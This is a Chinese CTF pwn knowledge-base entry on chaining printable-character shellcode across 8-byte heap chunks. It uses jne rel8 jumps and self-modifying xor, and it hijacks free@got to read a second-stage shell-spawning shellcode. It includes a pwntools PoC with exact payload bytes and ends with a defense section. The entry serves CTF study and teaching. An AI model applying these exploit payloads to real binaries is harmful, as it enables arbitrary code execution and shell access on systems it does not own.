---
id: ctf-pwn-visible-char-shellcode-chain-rel8-two-stage-read
title: 可见字符 + 每块 8 字节双限制：用 jne rel8 串起受限 shellcode 链，先 read 载入二阶段完整 shellcode
type: scenario
domain: ctf
path: ctf/pwn
technique: visible-char-shellcode-chain-jne-rel8-two-stage-read
tags:
- pwn
- shellcode
- visible-char
- shellcode-chain
- two-stage
- jne-rel8
- self-modifying
- i386
- heap
- got-hijack
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1227
  verified_at: '2026-12-14T07:14:45+08:00'
  notes: 已对照原文全文核对；jne rel8链与负偏移xor 0xFF改写、二阶段read与原文一致；已修正白名单含0x00的描述及PoC中改写int 0x80字节的块号注释
url: /docs/ctf/pwn/ctf-pwn-visible-char-shellcode-chain-rel8-two-stage-read/
draft: false
kb_aliases:
- 可见字符 shellcode 链
- 8 字节堆块拼接受限 shellcode
- jne 相对跳转串联
- 二阶段 shellcode read 加载
- xor 改写跳转偏移
---

## 一句话结论

当输入同时受"只允许可见字符"和"每块只能写 8 字节"双重限制时，可把受限 shellcode 拆成多个 8 字节片段分散在固定间隔的堆块里，用白名单内的 `jne rel8`（0x75）串联（负偏移字节先用可见字节占位、运行时 `xor` 0xFF 改写），先拼出 `read(0, heap, size)` 的系统调用，把不受限的完整 shellcode 读进堆后跳过去执行。

## 原理

- **双重约束**：白名单为可见字符区（原文 fuzz 结果另含 0x00），排除 0x80 以上、CD 80、EB 等字节；每块只能写 8 字节，块数据区地址间隔固定（本例 0x10）。任何"单块内写完整 shellcode"的路线都不成立，必须拆段。
- **控制流只能用 `jne rel8`**：0x75 落在可见字符区，`jmp rel8` 的 0xEB 不在白名单。前面 `xor` 指令结果非零使 ZF=0，`jne` 恒成立，等价于无条件跳转。`rel8 = 目标地址 − 下一条指令地址`。
- **负偏移的自修改**：反向跳转的偏移是 0x80 以上的补码字节，不可直接写；先写可见字节 `x = disp ^ 0xFF`，运行时用 `pop eax; dec eax` 得 al=0xFF，再 `xor byte ptr [ecx+off], al` 把占位字节改回真实偏移（如 disp=0xC9 时 x=0x36）。
- **参数借调用现场**：free(块) 时 eax=块指针 → `push eax; pop ecx` 作为 read 的 buf；`push 0x7a; pop edx` 作为 size；eax=3 用栈上的 0 + `xor al,0x33; xor al,0x30` 构造（0^0x33=0x33，^0x30=0x03）；ebx=0 取自现场或另行清零。
- **int 0x80 自修改**：与单块手写同一手法——占位字节 0x74、0x39 用 `xor al,0xB9` 改成 CD 80（0x74^0xB9=0xCD、0x39^0xB9=0x80），改写发生在执行流到达之前。
- **链式调度**：各片段用 jne 按 1→5→2→6→4 之类顺序在块间来回跳（具体顺序由偏移计算决定），最后一条 jne 跳回堆起始区域；此时 `read` 已把"填充 + 完整 shellcode"写入该区域，执行流落到二阶段。
- **为什么必须二阶段**：可见字符可表达的指令有限，难以直接完成 open/read/write 的复杂参数与长路径；先用受限链做一次 `read`，把任意字节的完整 shellcode 读进来，是通用破法。

## 触发条件

- 32 位 ELF，NX disabled，Partial RELRO，free GOT 可写。
- 每块内容上限 8 字节，块数据区地址固定间隔；越界索引可把块指针写入 free GOT。
- 白名单为可见字符区（本例另允许 0x00：0x20、0x30–0x39、0x41–0x5A、0x61–0x7A）。
- free 现场 eax=块指针，且 ebx/edx 有可利用的初值（需调试确认）。
- 存在一个已知/可泄漏的堆上区域，可作为二阶段 shellcode 的落点与跳转目标。

## 利用步骤

1. 计算 `offset = (free_got − 块数组基址)/步长`，使某次 `new` 的块指针写入 free@got；同时确定各块数据地址与间隔。
2. 规划各 8 字节块内容：块 1 设 ecx=heap、edx=0x7a 并前跳；块 5 把自身 jne 偏移改回负值跳回块 2；块 2 把 int 0x80 第一字节 0x74 改成 0xCD 并前跳；块 6 把第二字节 0x39 改成 0x80 并跳回块 4；块 4 构造 eax=3 后执行 int 0x80（read）。
3. 负偏移先写 `x = disp ^ 0xFF` 的可见字节，运行时用 `pop eax; dec eax; xor byte ptr [ecx+off], al` 改写。
4. 把各块内容写入对应块，并让第一段的块指针写入 free@got。
5. 触发 free：受限链执行 `read(0, heap, 0x7a)`；随后发送 `'a'*填充 + asm(shellcraft.sh())`。
6. read 返回后执行流落到刚写入的完整 shellcode，getshell。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
# 原文实例：块数据区间隔 0x10，offset 使块指针落在 free@got（地址按该题布局）
offset = (0x0804a014 - 0x0804A080) // 4
p.new(offset, b'PYjzZSu8')   # 50 59 6a 7a 5a 53 75 38: push eax;pop ecx;push 0x7a;pop edx;push ebx;jne
p.new(0,      b'4F0A5Su8')   # 34 46 30 41 35 53 75 38: xor al,0x46; xor [ecx+0x35],al; push ebx; jne
p.new(1,      b'11111111')   # 填充块
p.new(2,      b'X4340t9')    # 58 34 33 34 30 74 39: pop eax;xor al,0x33;xor al,0x30; 74 39 占位
p.new(3,      b'XH0AFu6')    # 58 48 30 41 46 75 36: pop eax;dec eax;xor [ecx+0x46],al 把自身 jne 偏移占位 0x36 改回 0xC9
p.new(4,      b'0A60AWua')   # 30 41 36 30 41 57 75 61: xor [ecx+0x36],al 补全 int 0x80 第二字节; xor [ecx+0x57],al 改写自身 jne 偏移后跳回块 4
p.delete(offset)             # free → free@got → 受限链
p.send(b'a' * 0x37 + asm(shellcraft.sh()))   # 二阶段完整 shellcode
```

块号、地址与每条 jne 的偏移都依赖该题堆布局与白名单，需按实际二进制重算；上例载荷字节均已落在可见字符区。

## 变体与关联

- **无字符限制时**：片段尾部可直接用 `E9 rel32`/`EB rel8` 拼接，见 `[[ctf-pwn-shellcode-chain-fragment-jmp-rel32-free-got]]`。
- **单块够大时**：不需要链和二阶段，直接写自修改的可见字符 shellcode，见 `[[ctf-pwn-visible-char-shellcode-self-modify-int80]]`。
- **工具化编码**：白名单较宽、只需避开少数字节时，可用 AE64 等编码器自动生成可见字符载荷，见 `[[ctf-pwn-visible-char-ae64-rdx-base-openat-sendfile-orw]]`；AE64 生成的载荷通常远超 8 字节，不适用于本场景。
- **二阶段思路的其它载体**：字节白名单下用 shmget/shmat 取 RWX 再 readv 二阶段，见 `[[ctf-pwn-shellcode-byte-whitelist-imul-add-xor-shmget-orw]]`；16 字节 push/pop 白名单 + ret 跳入预置 syscall 续写，见 `[[ctf-pwn-shellcode-16byte-whitelist-17th-unchecked-pop-ret-syscall]]`。

## 检测与防御

- 根本问题是"把用户可写内存当代码执行"：NX/W^X 直接阻断；GOT 全 RELRO 让 free@got 不可写。
- 字符白名单 + 长度限制的组合仍可被"分段链 + 自修改 + 二阶段加载"绕过，不能作为安全边界；校验必须覆盖全部写入字节并限制执行区域。
- 索引/偏移写必须做范围校验，块指针表不能被越界写。
- 真实软件中避免执行堆/栈上的数据，配合 CFI 与 seccomp 降低 shellcode 危害。
